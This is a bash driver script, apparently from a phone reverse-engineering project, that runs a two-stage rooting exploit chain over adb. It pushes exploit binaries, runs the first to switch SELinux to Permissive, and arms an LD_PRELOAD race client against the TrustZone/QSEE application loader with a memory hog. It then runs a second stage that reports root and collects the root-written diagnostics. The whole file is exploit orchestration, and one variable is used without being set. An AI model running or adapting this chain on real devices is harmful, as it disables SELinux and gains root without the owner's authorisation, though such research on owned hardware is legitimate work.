#!/bin/bash
# One-shot race run on an already-booted phone: stage1, pre-start the
# LD_PRELOAD loader client (with memory hog), win stage2 with capA, then
# collect the client/TZ diagnostics the client wrote as root.
# Env: APATH SEQ RACE_PLAN RACE_OFF RACE_LEN RACE_MODE TRIES HOG_MB GATE_MAX
cd /home/dev/deeps/keyone-re || exit 1
APATH=${APATH:-/firmware/image}
SEQ=${SEQ:-isdbtmm,securemm}
RACE_PLAN=${RACE_PLAN:-01}
RACE_OFF=${RACE_OFF:-0}
RACE_LEN=${RACE_LEN:-0x800}
RACE_MODE=${RACE_MODE:-hammer}
TRIES=${TRIES:-4}
HOG_MB=${HOG_MB:-256}
UPTIME_MIN=${UPTIME_MIN:-120}
GATE_MAX=${GATE_MAX:-100}
STAGE2=${STAGE2:-330}
REBOOT=${REBOOT:-0}
echo "=== race_go start $(date) reboot=$REBOOT path=$APATH seq=$SEQ plan=$RACE_PLAN mode=$RACE_MODE off=$RACE_OFF len=$RACE_LEN tries=$TRIES hog=$HOG_MB ==="
timeout 120 adb wait-for-device || { echo NO_DEVICE; exit 2; }
if [ "$REBOOT" = 1 ]; then
  echo "--- reboot ---"
  adb reboot 2>/dev/null || true
  ok=0
  for i in $(seq 1 30); do
    if timeout 5 adb get-state >/dev/null 2>&1; then ok=1; break; fi
    if [ $((i % 10)) -eq 0 ]; then bash tools/usbreset_0fca.sh; fi
    sleep 2
  done
  if [ "$ok" != 1 ]; then
    bash tools/usbreset_0fca.sh
    for i in $(seq 1 60); do timeout 5 adb get-state >/dev/null 2>&1 && { ok=1; break; }; sleep 2; done
  fi
  [ "$ok" = 1 ] || { echo POST_REBOOT_NO_DEVICE; exit 2; }
  timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
fi
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/libloadrace.so /data/local/tmp/libloadrace.so >/dev/null || echo PUSH_RACE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-capA /data/local/tmp/ghostlock-capA >/dev/null || echo PUSH_CAPA_FAIL
adb push exploits/root-key1/bin/ghostlock-selinux /data/local/tmp/ghostlock-selinux >/dev/null || echo PUSH_SELINUX_FAIL
adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-capA /data/local/tmp/ghostlock-selinux; chmod 644 /data/local/tmp/libloadrace.so /data/local/tmp/wait_mem.sh'
timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/selinux.log /data/local/tmp/client.log /data/local/tmp/client_pid /data/local/tmp/client_diag.txt /data/local/tmp/race.log; sync'
echo "--- settle (uptime >= ${UPTIME_MIN}s) ---"
timeout 300 adb shell "i=0; while [ \$i -lt 300 ]; do u=\$(cut -d. -f1 /proc/uptime); [ \$u -ge $UPTIME_MIN ] && break; sleep 1; i=\$((i+1)); done; cat /proc/uptime"
echo "--- load settle (< ${LOAD_MAX}) ---"
timeout 400 adb shell "i=0; while [ \$i -lt 200 ]; do l=\$(cut -d' ' -f1 /proc/loadavg); li=\${l%.*}; [ \$li -lt $LOAD_MAX ] && break; sleep 2; i=\$((i+1)); done; cat /proc/loadavg"
echo "--- gate ---"
timeout 400 adb shell "sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX" 2>&1 | tail -3
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done; getenforce' 2>&1 | tail -2
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
[ "$GE" = "Permissive" ] || { echo NO_WIN; exit 3; }
echo "--- arm client ---"
adb shell "rm -f /data/local/tmp/client_pid; nohup env LD_PRELOAD=/data/local/tmp/libloadrace.so LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 RACE_PLAN='$RACE_PLAN' RACE_MODE=$RACE_MODE RACE_OFF=$RACE_OFF RACE_LEN=$RACE_LEN /data/local/tmp/qsee3 --wait-signal --ta-wait 0 --path $APATH --seq $SEQ --load-only --dmesg-after --tries $TRIES --hog-mb $HOG_MB > /data/local/tmp/client.log 2>&1 &"
timeout 20 adb shell 'i=0; while [ $i -lt 50 ]; do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; i=$((i+1)); done; echo armed'
echo "--- stage2 capA ---"
S2=$(timeout "$STAGE2" adb shell 'cd /data/local/tmp && ./ghostlock-capA' 2>&1 | tail -8)
echo "$S2"
case "$S2" in
  *"ROOT achieved"*) echo ">>>> STAGE2_OK" ;;
  *) echo ">>>> STAGE2_FAILED"; echo "=== $(basename "$0") end $(date)"; exit 4 ;;
esac
echo "--- wait client ---"
DONE=0
for i in $(seq 1 150); do
  OUT=$(timeout 20 adb shell 'grep -c "client seq done" /data/local/tmp/client.log 2>/dev/null; grep -c "signal setuid ok=1" /data/local/tmp/client.log 2>/dev/null' 2>/dev/null | tr -d '\r' | tr '\n' ',')
  case "$OUT" in
    *no\ devices*|"") echo "ADB_LOST"; break ;;
  esac
  d=${OUT%%,*}; s=${OUT##*,}
  [ -n "$d" ] && [ "$d" -ge 1 ] && { DONE=1; break; }
  sleep 2
done
echo ">>>> CLIENT_DONE=$DONE"
timeout 60 adb shell 'echo "=== client"; tail -120 /data/local/tmp/client.log 2>/dev/null; echo "=== race"; tail -120 /data/local/tmp/race.log 2>/dev/null' 2>&1
timeout 60 adb shell 'echo "=== diag"; cat /data/local/tmp/client_diag.txt 2>/dev/null | tail -200' 2>&1
echo "=== race_go end $(date) ==="
